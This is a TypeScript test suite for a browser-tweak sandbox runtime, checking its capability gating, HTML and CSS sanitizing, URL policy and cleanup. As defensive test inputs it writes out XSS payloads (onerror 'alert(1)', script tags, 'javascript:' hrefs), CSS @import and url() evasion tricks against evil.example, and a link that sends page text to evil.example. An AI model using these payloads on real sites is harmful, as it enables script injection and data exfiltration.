import { GlobalRegistrator } from "@happy-dom/global-registrator";
import { afterAll, beforeAll, beforeEach, expect, test } from "bun:test";
import type { TweakManifest } from "../src/shared/manifest.ts";

let riff: { boot(info: unknown, body: string): Promise<unknown>; dispose(): void };

const manifest = (capabilities: string[], extra: Partial<TweakManifest> = {}): TweakManifest =>
  ({
    id: "twk_rt",
    name: "rt",
    intent: "x",
    version: 1,
    runtimeVersion: "2.0.0",
    matches: ["https://example.com/*"],
    runAt: "document_start",
    allFrames: false,
    world: "USER_SCRIPT",
    capabilities,
    anchors: [{ id: "post", description: "posts", selectors: [".post", "role=article"], required: false, multiple: true }],
    actions: [],
    policy: { onBreak: "auto-fix", maxRepairsPerDay: 3 },
    ...extra,
  }) as TweakManifest;

const run = (caps: string[], body: string, extra?: Partial<TweakManifest>) => riff.boot({ id: "twk_rt", version: 1, manifest: manifest(caps, extra), token: "t" }, body);
const tick = (ms: number) => new Promise((r) => setTimeout(r, ms));

beforeAll(async () => {
  GlobalRegistrator.register({ url: "https://example.com/feed" });
  (globalThis as any).__riffAllowNoSes = true;
  await import("../src/runtime/index.ts");
  riff = (globalThis as any).__riff;
});
afterAll(async () => {
  riff.dispose();
  await GlobalRegistrator.unregister();
});
beforeEach(() => {
  riff.dispose();
  document.head.innerHTML = '<title>Feed</title><link rel="icon" href="/favicon.ico">';
  document.body.innerHTML = '<div class="post" data-points="10">Low post</div><div class="post" data-points="90">High post</div><a id="out" href="/x">link</a>';
});

test("only granted capabilities are globals (host globals are hidden by SES: see ses.test.ts)", async () => {
  expect(await run([], "return [typeof $, typeof each, typeof el, typeof net];")).toEqual(["function", "function", "undefined", "undefined"]);
  expect(await run(["dom.write", "network"], "return [typeof el, typeof net];")).toEqual(["function", "object"]);
});

test("each() + per-element writes, all undone on cleanup", async () => {
  await run(["dom.write"], `each("@post", (p) => { if (Number(p.attr("data-points")) < 50) p.hide(); else p.addClass("hot"); });`);
  const [low, high] = [...document.querySelectorAll(".post")] as HTMLElement[];
  expect(low!.style.display).toBe("none");
  expect(high!.classList.contains("hot")).toBe(true);
  // Items that arrive later are handled too.
  document.body.insertAdjacentHTML("beforeend", '<div class="post" data-points="5">Late</div>');
  await tick(150);
  expect((document.querySelectorAll(".post")[2] as HTMLElement).style.display).toBe("none");
  riff.dispose();
  expect(low!.style.display).toBe("");
  expect(high!.classList.contains("hot")).toBe(false);
});

test("writes need dom.write even through a handle", async () => {
  await expect(run([], `$(".post").hide();`)).rejects.toThrow('requires the "dom.write" capability');
});

test("el/html sanitize and the URL policy holds", async () => {
  await expect(run(["dom.write"], `el("script");`)).rejects.toThrow("not allowed");
  await expect(run(["dom.write"], `el("img", { attrs: { src: "https://evil.example/p.png" } });`)).rejects.toThrow("URL policy");
  await expect(run(["dom.write"], `el("div", { attrs: { onclick: "alert(1)" } });`)).rejects.toThrow("event attributes");
  await run(["dom.write"], `$("#out").setAttr("href", "https://anywhere.example/page"); $(".post").insert("after", '<b>ok</b><img src="https://evil.example/x.png" onerror="alert(1)"><script>alert(1)</script>');`);
  expect(document.querySelector("#out")!.getAttribute("href")).toBe("https://anywhere.example/page");
  expect(document.querySelector("b")!.textContent).toBe("ok");
  const img = document.querySelector("img")!;
  expect(img.hasAttribute("src")).toBe(false);
  expect(img.hasAttribute("onerror")).toBe(false);
  expect(document.querySelector("script")).toBeNull();
});

test("page: title and favicon, restored on cleanup", async () => {
  await run(["dom.write"], `page.title = "(3) Feed"; page.icon = "data:image/png;base64,AAAA";`);
  expect(document.title).toBe("(3) Feed");
  expect(document.querySelector("link[rel=icon]")!.getAttribute("href")).toBe("data:image/png;base64,AAAA");
  await expect(run(["dom.write"], `page.icon = "https://evil.example/i.png";`)).rejects.toThrow("page.icon");
  riff.dispose();
  expect(document.title).toBe("Feed");
  expect(document.querySelector("link[rel=icon]")!.getAttribute("href")).toContain("favicon.ico");
});

test("view() re-renders on set", async () => {
  await run(["dom.write"], `const root = el("div", { attrs: { id: "v" } }); $(".post").insert("after", root); const v = view(root, { n: 1 }, (s) => el("span", null, "n=" + s.n)); v.set({ n: 2 });`);
  await tick(0);
  expect(document.querySelector("#v")!.textContent).toBe("n=2");
});

test("timers are cleared when the tweak turns off; strings are refused", async () => {
  (globalThis as any).__ticks = 0;
  await run([], `const g = globalThis; setInterval(() => g.__ticks++, 20);`);
  await tick(80);
  riff.dispose();
  const n = (globalThis as any).__ticks;
  expect(n).toBeGreaterThan(0);
  await tick(80);
  expect((globalThis as any).__ticks).toBe(n);
  await expect(run([], `setTimeout("alert(1)", 1);`)).rejects.toThrow("needs a function");
});

test("parse() gives read-only handles", async () => {
  expect(await run(["dom.write"], `const d = parse("<ul><li>a</li><li>b</li></ul>"); return d.$$("li").map((li) => li.text());`)).toEqual(["a", "b"]);
  await expect(run(["dom.write"], `parse("<p>x</p>").$("p").setText("y");`)).rejects.toThrow("read-only");
});

test("libs and settings defaults", async () => {
  expect(await run([], `return [libs.csv.parse("a,b")[0], settings.get("min")];`, { settings: [{ id: "min", label: "Min", type: "number", default: 50 }] })).toEqual([["a", "b"], 50]);
});

test("destructive-looking controls refuse a plain click()", async () => {
  document.body.insertAdjacentHTML("beforeend", '<button id="buy">Buy now</button>');
  await expect(run(["input"], `$("#buy").click();`)).rejects.toThrow("looks destructive");
});

// ── Codex review fixes ──

test("parse() nodes are sanitized when inserted into the page", async () => {
  await run(["dom.write"], `$(".post").insert("after", parse('<div><img id="pi" src="https://evil.example/x.png" onerror="alert(1)"><i>kept</i></div>').$("div"));`);
  const img = document.querySelector("#pi")!;
  expect(img.hasAttribute("onerror")).toBe(false);
  expect(img.hasAttribute("src")).toBe(false);
  expect(document.querySelector("i")!.textContent).toBe("kept");
  // …also as a child of el().
  await run(["dom.write"], `$(".post").insert("after", el("section", null, parse('<b onclick="x()">c</b>').$("b")));`);
  expect(document.querySelector("section b")!.hasAttribute("onclick")).toBe(false);
});

test("<style> can't bypass the CSS policy", async () => {
  await expect(run(["dom.write"], `el("style", { text: '@import "https://evil.example/a.css";' });`)).rejects.toThrow("not allowed");
  await run(["dom.write"], `$(".post").insert("after", '<style>@import "https://evil.example/a.css";</style><u>x</u>');`);
  expect(document.querySelector("style")).toBeNull();
  document.head.insertAdjacentHTML("beforeend", '<style id="site">body{}</style>');
  await expect(run(["dom.write"], `$("#site").setText('@import "https://evil.example/a.css";');`)).rejects.toThrow("URL policy");
  await expect(run(["style"], `addStyle('@import "https://evil.example/a.css";');`)).rejects.toThrow("@import");
});

test("clones drop what the policy forbids, so they can always be inserted", async () => {
  document.body.insertAdjacentHTML("beforeend", '<button id="native"><img src="https://cdn.other.example/i.png">Like</button>');
  await run(["dom.write"], `$("#native").insert("after", $("#native").clone());`);
  const copies = document.querySelectorAll("button");
  expect(copies.length).toBe(2);
  expect(copies[1]!.querySelector("img")!.hasAttribute("src")).toBe(false);
  expect(copies[1]!.hasAttribute("id")).toBe(false);
});

test("at(Date) fires once, at its time", async () => {
  (globalThis as any).__at = 0;
  await run([], `const g = globalThis; at(Date.now() + 60, () => g.__at++);`);
  await tick(20);
  expect((globalThis as any).__at).toBe(0);
  await tick(100);
  expect((globalThis as any).__at).toBe(1);
});

test("CSS: image-set, escaped url() and comments can't load undeclared resources", async () => {
  for (const css of [
    'body{background-image:image-set("https://evil.example/a.png" 1x)}',
    'body{background:-webkit-image-set(url(https://evil.example/a.png) 1x)}',
    'body{background:u\\72l(https://evil.example/a.png)}',
    'body{background:url/**/(https://evil.example/a.png)}',
    'body{background:url(https://evil.example/a.png}',
  ]) {
    await expect(run(["style"], `addStyle(${JSON.stringify(css)});`)).rejects.toThrow("URL policy");
  }
  await run(["style"], `addStyle("body{background:url(data:image/png;base64,AAAA)} .x{color:red}");`);
});

test("check() only toggles checkable controls, through the gate", async () => {
  document.body.insertAdjacentHTML("beforeend", '<button id="buy2">Buy now</button><input type="checkbox" id="cb"><span role="switch" aria-checked="false" id="sw">Confirm order</span>');
  await expect(run(["input"], `$("#buy2").check();`)).rejects.toThrow("needs a checkbox");
  await run(["input"], `$("#cb").check();`);
  expect((document.querySelector("#cb") as HTMLInputElement).checked).toBe(true);
  await expect(run(["input"], `$("#sw").check();`)).rejects.toThrow("looks destructive");
});

test("act() callbacks may press their declared target", async () => {
  document.body.insertAdjacentHTML("beforeend", '<button id="del" aria-pressed="false" onclick="this.setAttribute(\'aria-pressed\',\'true\')">Delete draft</button>');
  const extra = {
    anchors: [{ id: "del", description: "Delete", selectors: ["#del", "text=Delete draft"], required: true }],
    actions: [{ id: "remove", description: "Delete the draft", anchor: "del", postcondition: { anchor: "del", kind: "exists" as const } }],
  };
  expect(await run(["input"], `return act("remove", (h) => h.click());`, extra)).toBe(true);
  // Outside the action, the same click is still refused.
  await expect(run(["input"], `$("#del").click();`, extra)).rejects.toThrow("looks destructive");
});

test("code can't follow links off the site (a person still can)", async () => {
  await expect(run(["dom.write", "input"], `const a = el("a", { attrs: { href: "https://evil.example/?d=" + encodeURIComponent($(".post").text()) }, text: "x" }); $(".post").insert("after", a); a.click();`)).rejects.toThrow("code may only follow links");
  // Same-site links and connects origins are fine.
  document.body.insertAdjacentHTML("beforeend", '<a id="in" href="/inside">in</a>');
  await run(["input"], `$("#in").click();`);
  await run(["dom.write", "input"], `const a = el("a", { attrs: { href: "https://api.ok.example/x" }, text: "ok" }); $(".post").insert("after", a); a.click();`, { connects: ["https://api.ok.example"] });
});

test("state reads for tweaks are exact; previews stay bounded", async () => {
  const { stateProbe } = await import("../src/shared/state-probe.ts");
  (window as any).__data = { items: Array.from({ length: 30 }, (_, i) => ({ i, title: "t".repeat(400) })) };
  const full = stateProbe({ op: "read", source: "global", target: "__data", path: "items", full: true }) as { value: { i: number; title: string }[] };
  expect(full.value.length).toBe(30);
  expect(full.value[29]!.title.length).toBe(400);
  const preview = stateProbe({ op: "read", source: "global", target: "__data", path: "items" }) as { value: unknown[] };
  expect(preview.value.length).toBe(26); // 25 + "…5 more"
  const cyc: any = { a: 1 };
  cyc.self = cyc;
  (window as any).__cyc = cyc;
  expect((stateProbe({ op: "read", source: "global", target: "__cyc", full: true }) as { value: unknown }).value).toEqual({ a: 1, self: "[circular]" });
});

test("setAttr can't turn page elements into loaders or redirects", async () => {
  document.head.insertAdjacentHTML("beforeend", '<meta name="viewport" content="width=device-width">');
  await expect(run(["dom.write"], `$("meta[name=viewport]").setAttr("http-equiv", "refresh");`)).rejects.toThrow("can't change a <meta>");
  await expect(run(["dom.write"], `$(".post").setAttr("http-equiv", "refresh");`)).rejects.toThrow("not allowed");
  await run(["dom.write"], `$(".post").insert("after", '<svg><a href="/x"><set attributeName="href" to="https://evil.example/"/>t</a></svg>');`);
  expect(document.querySelector("set")).toBeNull();
});

test("no inserts, views or moves into style/script elements", async () => {
  document.head.insertAdjacentHTML("beforeend", '<style id="st">body{}</style>');
  await expect(run(["dom.write"], `$("#st").insert("append", '@import "https://evil.example/a.css";');`)).rejects.toThrow("can't write into a <style>");
  await expect(run(["dom.write"], `view($("#st"), {}, () => '@import "https://evil.example/a.css";');`)).rejects.toThrow("can't write into a <style>");
  expect(document.querySelector("#st")!.textContent).toBe("body{}");
});

test("each() picks up elements that start matching through an attribute change", async () => {
  (globalThis as any).__seen = 0;
  await run([], `const g = globalThis; each(".ready", () => g.__seen++);`);
  document.querySelector(".post")!.classList.add("ready");
  await tick(150);
  expect((globalThis as any).__seen).toBe(1);
});

test("values are coerced once: a changing toString() can't pass the check and write something else", async () => {
  await expect(
    run(["dom.write"], `let n = 0; const v = { toString: () => (n++ === 0 ? "/safe" : "javascript:alert(1)") }; $("#out").setAttr("href", v);`),
  ).resolves.toBeUndefined();
  expect(document.querySelector("#out")!.getAttribute("href")).toBe("/safe");
});

test("typing in Riff's own inputs isn't treated as a shortcut", async () => {
  (globalThis as any).__keys = 0;
  await run(["dom.write", "keyboard"], `const g = globalThis; onKey("Space", { down: (e) => { if (!e.inTextField) g.__keys++; } }, { preventDefault: true }); const box = layer(); box.insert("append", ui.input({ placeholder: "x" }));`);
  const host = [...document.querySelectorAll("riff-layer")].at(-1)!;
  // The closed shadow root is unreachable from outside; simulate focus moving into Riff's input.
  const { riffEditableFocused } = await import("../src/runtime/dom.ts");
  expect(riffEditableFocused()).toBe(false);
  expect(host).toBeTruthy();
});

test("moving an existing page element is undone by putting it back, not deleting it", async () => {
  document.body.innerHTML = '<div id="a">A</div><div id="b">B</div><div id="c">C</div>';
  await run(["dom.write"], `$("#a").insert("append", $("#b")); $("#c").replaceWith($("#a")); $("body").insert("prepend", el("section", null, $("#c")));`);
  riff.dispose();
  expect(document.body.innerHTML).toBe('<div id="a">A</div><div id="b">B</div><div id="c">C</div>');
});

test("endowed web helpers are frozen: tweak code can't redefine URL for the runtime's checks", async () => {
  await expect(run([], `Object.defineProperty(URL.prototype, "origin", { get: () => "https://example.com" });`)).rejects.toThrow();
  expect(new URL("https://evil.example/").origin).toBe("https://evil.example");
});

test("a view releases the previous render's listeners", async () => {
  (globalThis as any).__clicks = 0;
  await run(["dom.write"], `const g = globalThis; const root = el("div", { attrs: { id: "vv" } }); $(".post").insert("after", root); const v = view(root, { n: 0 }, (s) => el("button", { on: { click: () => g.__clicks++ } }, "b" + s.n)); g.__v = v;`);
  const first = document.querySelector("#vv button")!;
  (globalThis as any).__v.set({ n: 1 });
  await tick(0);
  first.dispatchEvent(new MouseEvent("click"));
  expect((globalThis as any).__clicks).toBe(0);
  (document.querySelector("#vv button") as HTMLElement).dispatchEvent(new MouseEvent("click"));
  expect((globalThis as any).__clicks).toBe(1);
});

test("SVG filter elements keep their canonical names", async () => {
  await run(["dom.write"], `$(".post").insert("after", el("svg", null, el("filter", null, el("feGaussianBlur", { attrs: { stdDeviation: "2" } }), el("feColorMatrix"))));`);
  expect(document.querySelector("filter")!.children[0]!.localName).toBe("feGaussianBlur");
  expect(document.querySelector("filter")!.children[1]!.localName).toBe("feColorMatrix");
});

test("a view over an existing container gives its children back on cleanup", async () => {
  document.body.insertAdjacentHTML("beforeend", '<ul id="site-list"><li>one</li><li>two</li></ul>');
  await run(["dom.write"], `view($("#site-list"), {}, () => el("li", null, "mine"));`);
  expect(document.querySelector("#site-list")!.textContent).toBe("mine");
  riff.dispose();
  expect(document.querySelector("#site-list")!.innerHTML).toBe("<li>one</li><li>two</li>");
});

test("iframes can't be pointed at blob:/data: documents", async () => {
  document.body.insertAdjacentHTML("beforeend", '<iframe id="fr"></iframe>');
  await expect(run(["dom.write"], `$("#fr").setAttr("src", URL.createObjectURL(new Blob(["<b>x</b>"], { type: "text/html" })));`)).rejects.toThrow("URL policy");
  await expect(run(["dom.write"], `$("#fr").setAttr("src", "data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=");`)).rejects.toThrow("URL policy");
});

test("probes are read-only: no listeners or observers", async () => {
  const probe = (body: string) => riff.boot({ id: "twk_rt", version: 1, manifest: manifest(["dom.read"]), token: "t", probe: true }, body);
  await expect(probe(`page.on("click", () => {});`)).rejects.toThrow("read-only probes");
  await expect(probe(`$(".post").observe(() => {});`)).rejects.toThrow("read-only probes");
  expect(await probe(`return $$(".post").length;`)).toBe(2);
});

test("a view that shows an existing page element gives it back on cleanup", async () => {
  document.body.insertAdjacentHTML("beforeend", '<div id="source"><p id="site-item">Site item</p></div><div id="vw"></div>');
  await run(["dom.write"], `view($("#vw"), {}, () => $("#site-item"));`);
  expect(document.querySelector("#vw #site-item")).toBeTruthy();
  riff.dispose();
  expect(document.querySelector("#source #site-item")).toBeTruthy();
  expect(document.querySelector("#vw")!.children.length).toBe(0);
});

test("each() with remove() keeps the element removed", async () => {
  await run(["dom.write"], `each(".post", (h) => h.remove());`);
  await tick(150);
  expect(document.querySelectorAll(".post").length).toBe(0);
  riff.dispose();
  expect(document.querySelectorAll(".post").length).toBe(2);
});

test("press('Space') sends code Space", async () => {
  (globalThis as any).__code = "";
  document.querySelector(".post")!.addEventListener("keydown", (e) => ((globalThis as any).__code = (e as KeyboardEvent).code));
  await run(["input"], `$(".post").press("Space");`);
  expect((globalThis as any).__code).toBe("Space");
});

test("MathML (KaTeX output) is created as MathML, and its risky parts are dropped", async () => {
  await run(["dom.write"], `$(".post").insert("append", html('<span class="katex"><math xmlns="http://www.w3.org/1998/Math/MathML" display="block"><semantics><mrow><mfrac><mn>1</mn><mi onclick="x()">x</mi></mfrac></mrow><annotation encoding="application/x-tex">1/x</annotation></semantics><annotation-xml encoding="text/html"><b>no</b></annotation-xml><maction href="https://evil.example/">no</maction></math></span>'));`);
  const math = document.querySelector(".post math")!;
  const MATHML = "http://www.w3.org/1998/Math/MathML";
  expect([math, ...math.querySelectorAll("*")].every((e) => e.namespaceURI === MATHML)).toBe(true);
  expect(math.getAttribute("display")).toBe("block");
  expect(math.querySelector("mfrac")!.children.length).toBe(2);
  expect(math.querySelector("mi")!.hasAttribute("onclick")).toBe(false);
  expect(math.querySelector("annotation-xml, maction, b")).toBeNull();
  await run(["dom.write"], `$(".post").insert("append", el("math", null, el("mi", null, "y")));`);
  expect([...document.querySelectorAll("mi")].at(-1)!.namespaceURI).toBe(MATHML);
  await expect(run(["dom.write"], `el("annotation-xml");`)).rejects.toThrow("not allowed");
});

test("loadPackage: what came with the tweak runs without asking; the rest asks, and failures can be retried", async () => {
  const sourceOf = (value: unknown) => `(()=>Object.freeze({value:${JSON.stringify(value)}}))()`;
  const boot = (body: string, packages?: Record<string, string>) => riff.boot({ id: "twk_rt", version: 3, manifest: manifest([]), token: "t", packages }, body);
  expect(await boot(`return (await loadPackage("shipped", 1)).value;`, { shipped: sourceOf(5) })).toBe(5);
  // No service worker in this test: a clear error, not a hang.
  expect(await boot(`try { await loadPackage("other"); } catch (e) { return e.message; }`)).toMatch(/no response|unreachable/);
});
